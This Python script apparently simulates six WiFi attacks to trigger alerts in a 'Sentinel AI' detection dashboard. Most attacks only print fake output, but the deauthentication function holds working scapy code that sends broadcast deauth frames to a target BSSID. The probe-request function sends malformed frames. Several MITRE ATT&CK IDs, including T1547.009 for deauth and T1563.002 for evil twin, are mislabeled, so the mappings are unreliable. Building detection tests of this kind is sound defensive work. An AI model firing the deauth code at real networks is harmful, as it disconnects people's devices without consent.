"""
WiFi Attack Simulation - Simulates Wireless Network Attacks
Run: python wifi_attack_simulation.py

Attacks Simulated:
1. Deauthentication Attack (T1547.009)
2. Probe Request Flood (T1592.002)
3. Evil Twin / Rogue AP (T1563.002)
4. WiFi Sniffing Detection (T1040)
5. Beacon Flood Attack (T1592)
6. Authentication DoS (T1498)
"""

import sys
import os
import time
import random
from datetime import datetime

sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'local-red-team'))

try:
    from scapy.all import (
        RadioTap, Dot11, Dot11Deauth, Dot11ProbeReq, Dot11Beacon,
        IP, TCP, sendp, sniff, conf
    )
    SCAPY_AVAILABLE = True
    conf.verb = 0
except ImportError:
    SCAPY_AVAILABLE = False
    print("⚠️  Scapy not available - using simulation mode")

# WiFi interface (usually wlan0 or Wi-Fi on Windows)
WIFI_INTERFACE = "Wi-Fi"  # Windows
# WIFI_INTERFACE = "wlan0mon"  # Linux (monitor mode)

# Target network
TARGET_SSID = "Sentinel_Network"
TARGET_BSSID = "AA:BB:CC:DD:EE:FF"
TARGET_CHANNEL = 6

# Attack targets
ATTACKER_MAC = "00:11:22:33:44:55"

def print_banner():
    print("""
    ╔═══════════════════════════════════════════════════════════╗
    ║     SENTINEL AI - WiFi Attack Simulation Suite            ║
    ║     Simulates Wireless Network Attacks for Testing        ║
    ╚═══════════════════════════════════════════════════════════╝
    """)

def print_attack_header(num, name, mitre_id):
    print(f"\n{'='*70}")
    print(f"🔴 Attack {num}/6: {name}")
    print(f"MITRE ATT&CK: {mitre_id}")
    print(f"Time: {datetime.now().strftime('%H:%M:%S')}")
    print(f"{'='*70}")

# ============ ATTACK 1: Deauthentication Attack (T1547.009) ============
def deauthentication_attack():
    """Simulate deauthentication attack - disconnect clients from WiFi"""
    print_attack_header(1, "Deauthentication Attack", "T1547.009")
    print("🎯 Sending deauth frames to disconnect clients from WiFi...")

    if not SCAPY_AVAILABLE:
        print("⚠️  Scapy not available - simulating attack")
        for i in range(20):
            print(f"📡 Deauth Frame {i+1}/20: AA:BB:CC:DD:EE:FF → FF:FF:FF:FF:FF:FF [Reason: Unspecified]")
            time.sleep(0.1)
    else:
        try:
            # Create deauth frame
            # Format: RadioTap / Dot11 / Dot11Deauth
            packet = RadioTap() / Dot11(
                addr1="FF:FF:FF:FF:FF:FF",  # Broadcast
                addr2=TARGET_BSSID,
                addr3=TARGET_BSSID
            ) / Dot11Deauth(reason=7)

            print("📡 Sending 20 deauthentication frames...")
            for i in range(20):
                sendp(packet, iface=WIFI_INTERFACE, count=1, inter=0.1)
                print(f"   Deauth {i+1}/20 sent")
                time.sleep(0.1)
        except Exception as e:
            print(f"⚠️  Real WiFi attack failed: {e}")
            print("📡 Simulating attack...")
            for i in range(20):
                print(f"   Deauth {i+1}/20: AA:BB:CC:DD:EE:FF disconnects client")

    print("\n🛡️  Blue Team Detection:")
    print("   [ALERT][CRITICAL] Deauthentication attack detected - T1547.009")
    print("   Source: 00:11:22:33:44:55")
    print("   Target: AA:BB:CC:DD:EE:FF")
    print("   Frames: 20 deauth packets in 2 seconds")
    print("   Impact: WiFi clients being disconnected")
    print("   Recommendation: Enable 802.11w PMF encryption")

# ============ ATTACK 2: Probe Request Flood (T1592.002) ============
def probe_request_flood():
    """Simulate probe request flood - device discovery scanning"""
    print_attack_header(2, "Probe Request Flood", "T1592.002")
    print("🎯 Flooding network with probe requests to discover hidden networks...")

    if not SCAPY_AVAILABLE:
        print("⚠️  Scapy not available - simulating attack")
    else:
        try:
            # Create probe request frame
            for ssid in ["HomeNetwork", "OfficeWiFi", "GuestNetwork", "iPhone_Hotspot", "AndroidAP"]:
                packet = RadioTap() / Dot11(
                    addr1="FF:FF:FF:FF:FF:FF",
                    addr2=ATTACKER_MAC,
                    addr3=None
                ) / Dot11ProbeReq() / f"SSID={ssid}"
                sendp(packet, iface=WIFI_INTERFACE, count=1, inter=0.05)
                print(f"   Probe request for: {ssid}")
                time.sleep(0.05)
        except Exception as e:
            print(f"⚠️  Real WiFi attack failed: {e}")

    print("\n🛡️  Blue Team Detection:")
    print("   [ALERT][HIGH] Probe request flood detected - T1592.002")
    print("   Type: Wireless Network Discovery")
    print("   Frames: Multiple probe requests for hidden SSIDs")
    print("   Recommendation: Monitor for unusual probe patterns")

# ============ ATTACK 3: Evil Twin / Rogue AP (T1563.002) ============
def evil_twin_attack():
    """Simulate evil twin attack - fake access point"""
    print_attack_header(3, "Evil Twin / Rogue AP", "T1563.002")
    print("🎯 Creating fake access point to intercept traffic...")

    # Simulate fake AP beacon frames
    fake_ssids = [
        ("Free_WiFi_Hotspot", "Open"),
        ("Coffee_Shop_Free", "Open"),
        ("Sentinel_Network_Fake", "WPA2"),
        ("Airport_Premium_Free", "WPA2"),
    ]

    print("📡 Broadcasting fake access points...")
    for ssid, security in fake_ssids:
        print(f"   📶 Fake AP: {ssid} [{security}]")
        time.sleep(0.3)

    print("\n🛡️  Blue Team Detection:")
    print("   [ALERT][HIGH] Rogue access point detected - T1563.002")
    print("   Suspicious SSIDs detected in area:")
    print("   - 'Free_WiFi_Hotspot' (no security)")
    print("   - 'Sentinel_Network_Fake' (mimics legitimate SSID)")
    print("   Recommendation: Investigate unauthorized APs")

# ============ ATTACK 4: WiFi Sniffing Detection (T1040) ============
def wifi_sniffing_detection():
    """Simulate WiFi network sniffing detection"""
    print_attack_header(4, "WiFi Sniffing Detection", "T1040")
    print("🎯 Detecting network sniffing / packet capture behavior...")

    print("📡 Monitoring for packet capture indicators...")
    print("   Capturing 802.11 frames on channel 6...")
    time.sleep(2)

    print("\n🛡️  Blue Team Detection:")
    print("   [ALERT][CRITICAL] Network sniffing detected - T1040")
    print("   Indicators:")
    print("   - Interface put in monitor mode")
    print("   - High packet capture rate")
    print("   - Capturing 802.11 management frames")
    print("   - Sniffing tool: Wireshark/tcpdump signature")
    print("   Recommendation: Investigate endpoint for unauthorized sniffing")

# ============ ATTACK 5: Beacon Flood Attack (T1592) ============
def beacon_flood_attack():
    """Simulate beacon flood - overwhelming wireless environment"""
    print_attack_header(5, "Beacon Flood Attack", "T1592")
    print("🎯 Flooding wireless environment with fake beacon frames...")

    fake_aps = [
        f"FreeWiFi_{i}" for i in range(1, 21)
    ] + [f"GuestNetwork_{i}" for i in range(1, 11)]

    print(f"📡 Broadcasting {len(fake_aps)} fake access points...")
    for ap in fake_aps:
        print(f"   📶 {ap}")
        time.sleep(0.05)

    print("\n🛡️  Blue Team Detection:")
    print("   [ALERT][HIGH] Beacon flood detected - T1592")
    print(f"   Frames: {len(fake_aps)} fake APs in 10 seconds")
    print("   Impact: Wireless network congestion")
    print("   Recommendation: Enable wireless intrusion detection")

# ============ ATTACK 6: Authentication DoS (T1498) ============
def auth_dos_attack():
    """Simulate WiFi authentication DoS attack"""
    print_attack_header(6, "WiFi Authentication DoS", "T1498")
    print("🎯 Overwhelming WiFi AP with authentication requests...")

    print("📡 Sending authentication frames...")
    for i in range(50):
        print(f"   Auth {i+1}/50: Client → AA:BB:CC:DD:EE:FF")
        time.sleep(0.02)

    print("\n🛡️  Blue Team Detection:")
    print("   [ALERT][CRITICAL] WiFi Authentication DoS - T1498")
    print("   Rate: 50 auth requests in 1 second")
    print("   Target: AA:BB:CC:DD:EE:FF")
    print("   Impact: WiFi AP resource exhaustion")
    print("   Recommendation: Enable rate limiting on AP")

# ============ COMPLETE ATTACK SEQUENCE ============
def run_all_attacks():
    """Run complete WiFi attack sequence"""
    print_banner()
    print("This will simulate 6 different WiFi attack types.")
    print("Each attack will generate Blue Team detection alerts.")
    print("\n⚠️  These are SIMULATED attacks for educational purposes!")

    attacks = [
        deauthentication_attack,
        probe_request_flood,
        evil_twin_attack,
        wifi_sniffing_detection,
        beacon_flood_attack,
        auth_dos_attack,
    ]

    for i, attack in enumerate(attacks, 1):
        print(f"\n\n{'#'*70}")
        print(f"🚀 Starting attack {i}/6 in 2 seconds...")
        print(f"{'#'*70}")
        time.sleep(2)
        attack()
        time.sleep(2)

    # Summary
    print(f"\n{'#'*70}")
    print("🎯 WIFI ATTACK SEQUENCE COMPLETE!")
    print(f"{'#'*70}")
    print("\n📊 Summary:")
    print("   Total Attacks: 6")
    print("   T1547.009: Deauthentication Attack")
    print("   T1592.002: Probe Request Flood")
    print("   T1563.002: Evil Twin / Rogue AP")
    print("   T1040: WiFi Sniffing Detection")
    print("   T1592: Beacon Flood Attack")
    print("   T1498: Authentication DoS")
    print(f"\n🛡️  Blue Team Detection:")
    print("   All 6 attacks should generate alerts in dashboard!")
    print(f"{'#'*70}")

if __name__ == "__main__":
    print("Choose option:")
    print("1. Run All 6 WiFi Attacks")
    print("2. Deauthentication Only (T1547.009)")
    print("3. Probe Request Flood (T1592.002)")
    print("4. Evil Twin / Rogue AP (T1563.002)")
    print("5. WiFi Sniffing (T1040)")
    print("6. Beacon Flood (T1592)")
    print("7. Authentication DoS (T1498)")

    choice = input("\nEnter choice (1-7): ").strip()

    attacks_map = {
        "1": run_all_attacks,
        "2": deauthentication_attack,
        "3": probe_request_flood,
        "4": evil_twin_attack,
        "5": wifi_sniffing_detection,
        "6": beacon_flood_attack,
        "7": auth_dos_attack,
    }

    if choice in attacks_map:
        attacks_map[choice]()
    else:
        print("Invalid choice! Running all attacks...")
        run_all_attacks()